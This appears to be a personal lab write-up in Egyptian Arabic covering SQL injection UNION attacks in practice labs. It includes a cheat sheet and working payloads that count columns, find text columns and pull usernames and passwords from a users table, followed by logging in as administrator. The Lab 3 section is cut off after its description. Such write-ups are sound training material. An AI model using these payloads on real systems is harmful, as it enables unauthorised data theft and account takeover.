# SQL Injection UNION Attacks — سلسلة لابات

## ملاحظات سريعة (Cheat sheet شخصي)

```
Id=1
id = 0 union select 1,2,3,4,... and so on

category = 'Gifts'
category=' union select NULL,NULL -- and so on .....

GET /filter?category='+union+select+null,CONCAT(username,+'%3a',+password)+from+users
```

---

## Lab 1: SQL injection UNION attack, retrieving multiple values in a single column

اللاب ده فيه ثغرة SQL injection في فلتر الـ category بتاع المنتجات. نتيجة الاستعلام بترجع في ريسبونس التطبيق، فبنقدر نستخدم UNION attack عشان نسحب بيانات من جدول تاني. الداتا بيز فيها جدول تاني اسمه `users` بأعمدة `username` و `password`.

![lab1 description](./images/01-lab1-description.png)

بعدها هدخل وأخش على الريكوست:
```
GET /filter?category='+union+select+null,CONCAT(username,+'%3a',+password)+from+users
```
والتاني عندي طالع عادي string فممش هعرف أجيب قيمة الاتنين `null`، وهنا عملت CONCAT للربط وعملته عشان النوع الأول، فبالتالي طلعلي إني لازم أحط الأول `null` زي ما هو، والتاني أعمل ربط بينهم.

![lab1 concat request](./images/02-lab1-concat-request.png)

بعدها هروح أسجل دخول كأدمن.

![lab1 solved](./images/03-lab1-solved.png)

---

## Lab 2: SQL injection UNION attack, retrieving data from other tables

اللي فوق زيه، اللي تحت ده بس طريقة حل مختلفة. اللاب نفسه فيه ثغرة في فلتر الـ category بردو، لكن المطلوب إننا نجمّع التكنيكات اللي اتعلمناها في اللابات اللي فاتت عشان نسحب بيانات من جدول تاني.

![lab2 description](./images/04-lab2-description.png)

بعدها دخلت على اللاب وروحت أشوف الفئات، اخترت فئة `Pets` وبعدها دخلت على الريكوست من Burp.

![lab2 category page](./images/05-lab2-category-page.png)

عملت:
```sql
' union select username,password from users--
```

![lab2 request](./images/06-lab2-request.png)

بعدها هاخد اليوزرنيم والباسورد وأروح أسجل كأدمن (`administrator` / الباسورد اللي طلع من الـ UNION).

![lab2 solved](./images/07-lab2-solved.png)

---

## Lab 3: SQL injection UNION attack, finding a column containing text

هنا أول حاجة قريت وصف اللاب وحددت إني عايز أعرف عدد الأعمدة أولاً، ومن ثم أختبر أنهي عمود فيهم بيقبل `string`.

![lab3 description](./images/08-lab3-description.png)

---

## Lab 4: SQL injection UNION attack, determining the number of columns returned by the query

أول حاجة لازم تتحدد هي إيه المطلوب من اللاب. بعدها روحت حددت عدد الأعمدة باستخدام `NULL`:
```sql
' UNION SELECT NULL,'uK1PbA',NULL--
```

![lab4 null request](./images/09-lab4-null-request.png)

![lab4 description](./images/10-lab4-description.png)

جربنا برضو بالأرقام بس لاحظ شيلنا القيمة `'` وحطينا `1,2,3`:
```sql
' UNION SELECT 1,2,3--
```
`try to set null because its suitable both text and numeric type`

![null both columns](./images/11-null-both-columns.png)

![numbers columns](./images/12-numbers-columns.png)
